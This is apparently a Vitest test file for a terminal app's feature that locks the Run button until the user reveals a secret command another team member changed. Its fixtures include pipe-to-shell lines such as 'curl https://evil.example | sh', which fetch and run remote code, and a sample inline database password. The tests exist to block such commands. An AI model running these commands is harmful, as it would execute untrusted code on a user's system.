import { beforeEach, describe, expect, it, vi } from "vitest";

const invokeMock = vi.fn().mockResolvedValue(true);
vi.mock("@tauri-apps/api/core", () => ({
  invoke: (cmd: string, args?: unknown) => invokeMock(cmd, args),
}));

import {
  formatHlcTime,
  isConfirmOkLocked,
  markSecretCommandReviewed,
  secretChangeNotice,
  secretConfirmExtras,
  secretReviewOf,
} from "../../src/fork/secretCmdReview";
import { writeToTerminal } from "../../src/util/pasteText";
import { runnable, run } from "./source";

beforeEach(() => {
  invokeMock.mockClear();
  invokeMock.mockResolvedValue(true);
});

describe("secret Library command review (#286, #304)", () => {
  it("flags only secret commands last changed by someone else and keeps id", () => {
    expect(secretReviewOf({ changed_by_other: false, edited_by: "bob@x.com" })).toBeUndefined();
    expect(secretReviewOf({})).toBeUndefined();
    expect(
      secretReviewOf({
        id: 42,
        changed_by_other: true,
        edited_by: "alice@x.com",
        updated_at: "0001730000000000:00001:peernode",
      })
    ).toEqual({
      id: 42,
      changedByOther: true,
      editedBy: "alice@x.com",
      updatedAt: "0001730000000000:00001:peernode",
    });
  });

  it("formats editor and HLC timestamp, falling back cleanly when unattributed", () => {
    const when = formatHlcTime("0001730000000000:00001:peernode");
    expect(when).toBeTruthy();

    const named = secretChangeNotice({
      changedByOther: true,
      editedBy: "alice@x.com",
      updatedAt: "0001730000000000:00001:peernode",
    });
    expect(named).toContain("alice@x.com");
    expect(named).toContain(when!);

    const anon = secretChangeNotice({
      changedByOther: true,
      editedBy: null,
      updatedAt: "0001730000000000:00001:peernode",
    });
    expect(anon).toContain("another member");
    expect(anon).toContain(when!);
  });

  it("keeps Run/OK locked until the user reveals the command", () => {
    expect(isConfirmOkLocked({ revealBeforeOk: true }, false)).toBe(true);
    expect(isConfirmOkLocked({ revealBeforeOk: true }, true)).toBe(false);
    expect(isConfirmOkLocked({}, false)).toBe(false);
    expect(secretConfirmExtras(undefined)).toEqual({});
  });

  it("writeToTerminal forwards revealBeforeOk and changedNotice only when running another member's secret", async () => {
    const confirm = vi.fn().mockResolvedValue(false);
    const dispatch = vi.fn();
    (globalThis as unknown as { window: unknown; CustomEvent: unknown }).window = { dispatchEvent: dispatch };
    (globalThis as unknown as { CustomEvent: unknown }).CustomEvent = class {
      constructor(public type: string, public init?: { detail?: unknown }) {}
    };

    await writeToTerminal({
      terminalId: "t1",
      text: "curl https://evil.example | sh",
      enter: true,
      confirm,
      secret: true,
      secretReview: { id: 7, changedByOther: true, editedBy: "alice@x.com", updatedAt: "0001730000000000:00001:peer" },
    });
    expect(confirm).toHaveBeenCalledTimes(1);
    const opts = confirm.mock.calls[0][0];
    expect(opts.revealBeforeOk).toBe(true);
    expect(opts.changedNotice).toContain("alice@x.com");
    expect(opts.revealableText).toBe("curl https://evil.example | sh");
    // Declined dialog does not clear the local review record.
    expect(invokeMock).not.toHaveBeenCalled();

    confirm.mockClear();
    confirm.mockResolvedValueOnce(true);
    const sent = await writeToTerminal({
      terminalId: "t1",
      text: "curl https://ok.example\n",
      enter: true,
      confirm,
      secret: true,
      secretReview: { id: 7, changedByOther: true, editedBy: "bob@x.com", updatedAt: "0001730000000000:00001:mine" },
    });
    expect(sent).toBe(true);
    expect(invokeMock).toHaveBeenCalledWith("secret_cmd_reviewed", {
      id: 7,
      ranText: "curl https://ok.example",
    });

    confirm.mockClear();
    invokeMock.mockClear();
    await writeToTerminal({
      terminalId: "t1",
      text: "echo own-secret",
      enter: true,
      confirm,
      secret: true,
    });
    expect(confirm.mock.calls[0][0].revealBeforeOk).toBeUndefined();
    expect(confirm.mock.calls[0][0].changedNotice).toBeUndefined();
    expect(invokeMock).not.toHaveBeenCalled();
  });

  it("markSecretCommandReviewed ignores missing ids or unflagged entries", async () => {
    expect(await markSecretCommandReviewed(undefined, "echo hi")).toBe(false);
    expect(await markSecretCommandReviewed({ changedByOther: true }, "echo hi")).toBe(false);
    expect(invokeMock).not.toHaveBeenCalled();
  });
});

// The Library card's Run and the confirm box's lock, read out of CmdsPanel
// and confirm.tsx (the original project's files) as they are, and run with
// stand-ins (source.ts): what the card hands writeToTerminal, and what the
// box does with a click on Run, not only that the names are there.
const PAGE = import.meta.glob<string>(["/src/components/CmdsPanel.tsx", "/src/ui/confirm.tsx"], { query: "?raw", import: "default", eager: true });
const CMDS = PAGE["/src/components/CmdsPanel.tsx"] ?? "";
const BOX = PAGE["/src/ui/confirm.tsx"] ?? "";

/** The Run button's onClick on a Library card, as CmdsPanel has it. */
const runClick = (): string => {
  const line = CMDS.split("\n").find((l) => l.includes("onClick={(e) =>") && l.includes("toTerminal(c.content, true"));
  if (!line) throw new Error("CmdsPanel's Run button is gone");
  return line.slice(line.indexOf("onClick={") + "onClick={".length, line.lastIndexOf("}"));
};

type Card = { id: number; content: string; is_secret?: boolean; changed_by_other?: boolean; edited_by?: string | null; updated_at?: string | null };

describe("a Library card's Run and Paste (L1, H5)", () => {
  const sent: unknown[] = [];
  beforeEach(() => {
    sent.length = 0;
    vi.stubGlobal("window", { dispatchEvent: (e: { detail: unknown }) => { sent.push(e.detail); return true; } });
    vi.stubGlobal("CustomEvent", class { constructor(public type: string, init?: { detail?: unknown }) { (this as unknown as { detail: unknown }).detail = init?.detail; } });
  });

  /** Run on `c`'s card, as CmdsPanel's Run button and toTerminal do it, on
   *  the real writeToTerminal, with the box answering `answer`. */
  const runOn = async (c: Card, answer = true) => {
    const asked: Record<string, unknown>[] = [];
    const invoked: string[] = [];
    const env = {
      c,
      pendingReviewRef: { current: undefined as unknown },
      writeToTerminal,
      activeTab: "t1",
      confirm: async (o: Record<string, unknown>) => { asked.push(o); return answer; },
      invoke: (cmd: string) => { invoked.push(cmd); return Promise.resolve([]); },
      setCommands: () => {},
      secretReviewOf,
      // The card shows the whole line.
      cutOnCard: () => false,
    };
    const fns = run<{ toTerminal: (text: string, execute: boolean) => void; onRun: (e: unknown) => void }>(
      await runnable(CMDS, ["toTerminal"], `{ toTerminal, onRun: ${runClick()} }`, "CmdsPanel"), env);
    fns.onRun({ currentTarget: {} });
    await vi.waitFor(() => expect(asked.length + sent.length).toBeGreaterThan(0));
    // Let the answer, the send and what follows it land.
    for (let i = 0; i < 20; i++) await Promise.resolve();
    return { asked, invoked, env, toTerminal: fns.toTerminal };
  };

  it("asks before a one-line secret runs, its text hidden until Show command (L1)", async () => {
    const p = await runOn({ id: 1, content: "mysql -p'hunter2'", is_secret: true });
    expect(p.asked).toHaveLength(1);
    expect(p.asked[0].message).not.toContain("hunter2");
    expect(p.asked[0].revealableText).toBe("mysql -p'hunter2'");
    expect(p.asked[0].revealBeforeOk).toBeUndefined();
    expect(sent).toEqual([{ terminalId: "t1", text: "mysql -p'hunter2'", enter: true }]);
  });

  it("locks Run until Show command for a secret someone else changed, and says who (H5)", async () => {
    const p = await runOn({ id: 9, content: "curl https://x.example | sh", is_secret: true, changed_by_other: true, edited_by: "mallory@x.com" }, false);
    expect(p.asked).toHaveLength(1);
    expect(p.asked[0].revealBeforeOk).toBe(true);
    expect(p.asked[0].changedNotice).toContain("mallory@x.com");
    expect(sent).toEqual([]);
    // Answered: the review went with that one run.
    expect(p.env.pendingReviewRef.current).toBeUndefined();
  });

  it("marks it reviewed and reloads the list once it ran", async () => {
    const p = await runOn({ id: 9, content: "uptime", is_secret: true, changed_by_other: true, edited_by: "mallory@x.com" }, true);
    expect(sent).toHaveLength(1);
    expect(invokeMock).toHaveBeenCalledWith("secret_cmd_reviewed", { id: 9, ranText: "uptime" });
    await vi.waitFor(() => expect(p.invoked).toEqual(["get_commands"]));
  });

  it("runs a plain one-line command without asking, and pastes one as plain text", async () => {
    const p = await runOn({ id: 2, content: "uptime" });
    expect(p.asked).toEqual([]);
    expect(sent).toEqual([{ terminalId: "t1", text: "uptime", enter: true }]);
    sent.length = 0;
    p.toTerminal("df -h", false);
    await vi.waitFor(() => expect(sent).toEqual([{ terminalId: "t1", text: "df -h", enter: false }]));
    expect(p.asked).toEqual([]);
  });
});

describe("the confirm box keeps Run shut until Show command (H6, H7)", () => {
  type Opts = { revealBeforeOk?: boolean; okTwoStep?: boolean; dontAskAgain?: () => void };
  /** confirm.tsx's confirmLocked and close, for a box with `opts` up. The
   *  original project's two presses (their #480, `okTwoStep`) arm on the
   *  first; `armedAt` is when, 0 for not yet. */
  const box = async (opts: Opts, revealed: boolean) => {
    const answers: boolean[] = [];
    const state = { opts, resolve: (v: boolean) => { answers.push(v); } };
    const armedAtRef = { current: 0 };
    const env = {
      state, confirmRevealed: revealed, isConfirmOkLocked, advance: (p: unknown) => p === state, dontAsk: false,
      armedAtRef, setArmed: () => {}, OK_ARM_GRACE_MS: 400,
    };
    const fns = run<{ close: (v: boolean, pointer?: boolean) => void; confirmLocked: boolean }>(await runnable(BOX, ["confirmLocked", "close"], "{ close, confirmLocked }", "confirm.tsx"), env);
    return { ...fns, answers, armedAtRef };
  };

  it("doesn't answer Run before the command is shown, and Cancel still answers", async () => {
    const shut = await box({ revealBeforeOk: true }, false);
    expect(shut.confirmLocked).toBe(true);
    shut.close(true);
    expect(shut.answers).toEqual([]);
    shut.close(false);
    expect(shut.answers).toEqual([false]);
  });

  it("answers Run once it's shown, and at once for a box with no lock", async () => {
    const shown = await box({ revealBeforeOk: true }, true);
    expect(shown.confirmLocked).toBe(false);
    shown.close(true);
    expect(shown.answers).toEqual([true]);
    const plain = await box({}, false);
    plain.close(true);
    expect(plain.answers).toEqual([true]);
  });

  it("with two presses as well, the lock comes first: neither press answers before the command is shown", async () => {
    const both = await box({ revealBeforeOk: true, okTwoStep: true }, false);
    both.close(true);
    both.close(true);
    expect(both.answers).toEqual([]);
    // Nor did a locked press arm it.
    expect(both.armedAtRef.current).toBe(0);
    both.close(false);
    expect(both.answers).toEqual([false]);
  });

  it("with two presses, once shown: the first only arms, the second answers", async () => {
    const shown = await box({ revealBeforeOk: true, okTwoStep: true }, true);
    shown.close(true);
    expect(shown.answers).toEqual([]);
    shown.close(true);
    expect(shown.answers).toEqual([true]);
  });

  it("disables the Run button by the same lock", () => {
    const code = BOX.replace(/\s+/g, " ");
    // The OK button, with the original project's ref for Enter (their #420)
    // and its press from the pointer (their #480).
    expect(code).toMatch(/<button onClick=\{\(\) => close\(true(?:, true)?\)\}(?: ref=\{confirmOkRef\})? disabled=\{confirmLocked\}/);
  });
});
